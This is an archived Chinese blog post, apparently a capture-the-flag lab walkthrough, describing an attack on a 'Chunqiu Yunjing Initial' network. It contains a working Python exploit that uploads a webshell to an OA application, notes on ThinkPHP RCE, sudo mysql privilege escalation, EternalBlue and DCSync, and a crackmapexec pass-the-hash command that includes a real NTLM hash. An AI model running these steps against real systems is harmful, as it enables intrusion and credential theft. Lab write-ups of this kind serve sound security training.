---
title: 春秋云镜-Initial
author: AsaL1n
blog_name: A day in AsaL1n
blog_url: https://asal1n.github.io/
source_url: https://asal1n.github.io/2024/07/11/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Initial
published_at: '2024-07-10'
archived_at: '2026-12-29'
category: 01-web-security
tags: []
summary: 我顶！ 春秋云镜-Initial外网开始的时候给了一个ip 直接扫描端口 80端口 上去看看 注意到是title 明显是thinkphp 工具跑一下 发现存在ThinkPHP 5.0.23 RCE 一键getshell之后 蚁剑连接
  上传linux-exploit-suggester 到tmp目录下 提权 可以看到su...
license: 版权归原作者所有
content_hash: sha256:319ef4a75d74e3219cc32f190cb526e938240fb1cd137bc0d52742dab7d187bb
---

> **原文标题**：春秋云镜-Initial
> **作者 / 博客**：AsaL1n（[A day in AsaL1n](https://asal1n.github.io/)）
> **原文链接**：<https://asal1n.github.io/2024/07/11/%E6%98%A5%E7%A7%8B%E4%BA%91%E9%95%9C-Initial>
> **发布日期**：2024-07-10 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

> 我顶！

## 外网

开始的时候给了一个ip 直接扫描端口

![image-20240711142405669](./images/01.webp)

80端口 上去看看

注意到是title 明显是thinkphp

![image-20240711142625959](./images/02.webp)

工具跑一下 发现存在ThinkPHP 5.0.23 RCE

![image-20240711142710207](./images/03.webp)

一键getshell之后 蚁剑连接

上传linux-exploit-suggester 到tmp目录下 提权

![image-20240711143055046](./images/04.webp)

可以看到sudo 提权

sudo -l 查看

![image-20240711143303675](./images/05.webp)

mysql存在sudo权限

![image-20240711143523781](./images/06.webp)

注意的是蚁剑的shell是模拟出来的shell 不能直接使用/bin/sh 提权

得到flag1

```
flag{60b53231-
```

查看内网ip

![image-20240711144248224](./images/07.png)

上传 fscan 扫描内网

![image-20240711144418930](./images/08.webp)

搭建代理 传递流量出来

## 172.22.1.18

![image-20240711161126409](./images/09.webp)

弱密码admin/admin123 登录

![image-20240711161206244](./images/10.webp)

网上翻找有没有payload

```python
import requests

session = requests.session()

url_pre = 'http://172.22.1.18/'
url1 = url_pre + '?a=check&m=login&d=&ajaxbool=true&rnd=533953'
url2 = url_pre + '/index.php?a=upfile&m=upload&d=public&maxsize=100&ajaxbool=true&rnd=798913'
url3 = url_pre + '/task.php?m=qcloudCos|runt&a=run&fileid=11'

data1 = {
    'rempass': '0',
    'jmpass': 'false',
    'device': '1625884034525',
    'ltype': '0',
    'adminuser': 'YWRtaW4=',
    'adminpass': 'YWRtaW4xMjM=',
    'yanzm': ''
}

r = session.post(url1, data=data1)
r = session.post(url2, files={'file': open("D:\\Desktop\\1.php", 'r+')})

filepath = str(r.json()['filepath'])
filepath = "/" + filepath.split('.uptemp')[0] + '.php'
id = r.json()['id']

url3 = url_pre + f'/task.php?m=qcloudCos|runt&a=run&fileid={id}'

r = session.get(url3)
r = session.get(url_pre + filepath + "?1=system('dir');")
print(r.text)
```

一句话木马连接 得到第二段flag

![image-20240711162151167](./images/11.webp)

```
flag02: 2ce3-4813-87d4-
```

## 172.22.1.21

扫出来存在MS17-010 永恒之蓝漏洞 msfpayload直接打就行

![image-20240711163402552](./images/12.webp)

shell 进入交互shell 查看 没存在flag

![image-20240711163630848](./images/13.webp)

## 172.22.1.2(DC)

DCsync导出域内用户hash

![image-20240711164118443](./images/14.webp)

```
proxychains crackmapexec smb 172.22.1.2 -u administrator -H10cf89a850fb1cdbe6bb432b859164c8 -d xiaorang.lab -x "type Users\Administrator\flag\flag03.txt"
```

得到flag3

```
flag03: e8f88d0d43d6}
```

![image-20240711170802948](./images/15.webp)
